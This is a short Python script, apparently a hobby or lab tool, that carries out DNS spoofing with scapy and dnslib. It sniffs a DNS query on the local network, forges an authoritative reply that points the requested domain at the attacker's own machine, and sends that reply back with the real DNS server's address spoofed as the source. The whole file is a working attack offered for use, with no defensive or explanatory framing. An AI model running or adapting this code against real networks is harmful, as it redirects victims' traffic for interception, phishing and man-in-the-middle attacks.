from dnslib import DNSRecord, DNSHeader, RR, QTYPE, A
import socket
from scapy.all import *
from scapy.layers.dns import *

#variables
hostname = socket.gethostname()
redirect_ip = socket.gethostbyname(hostname)

def sniff_packet() -> Packet:
    conf.sniff_promisc = False
    pkt = sniff(filter="udp port 53", count=1)
    return pkt[0]

def to_dns_record(pkt) -> DNSRecord:
    return DNSRecord.parse(bytes(pkt[DNS]))

def make_poison_reply(dns_record, ip) -> DNSRecord:
    domain = str(dns_record.q.qname)
    domain = domain[:-1]  # remove last one because for some reason there is a dor
    reply = DNSRecord(DNSHeader(id=dns_record.header.id, qr=1, aa=1, ra=1), q=dns_record.q)
    reply.add_answer(RR(domain, QTYPE.A, rdata=A(ip)))
    return reply


if __name__ == "__main__":
    gettingTraffic = False
    while not gettingTraffic:
        pkt = sniff_packet()
        ip_src = pkt[IP].src
        dns_query = pkt[DNS].qd.qname.decode('utf-8')
        print(f"DNS Query from {ip_src}: {dns_query}")
        dns = to_dns_record(pkt)
        reply = make_poison_reply(dns, redirect_ip)
        reply_pkt = (
            IP(dst=pkt[IP].src, src=pkt[IP].dst) /
            UDP(dport=pkt[UDP].sport, sport=pkt[UDP].dport) /
            Raw(load=reply.pack())
        )
        send(reply_pkt)

        gettingTraffic = True

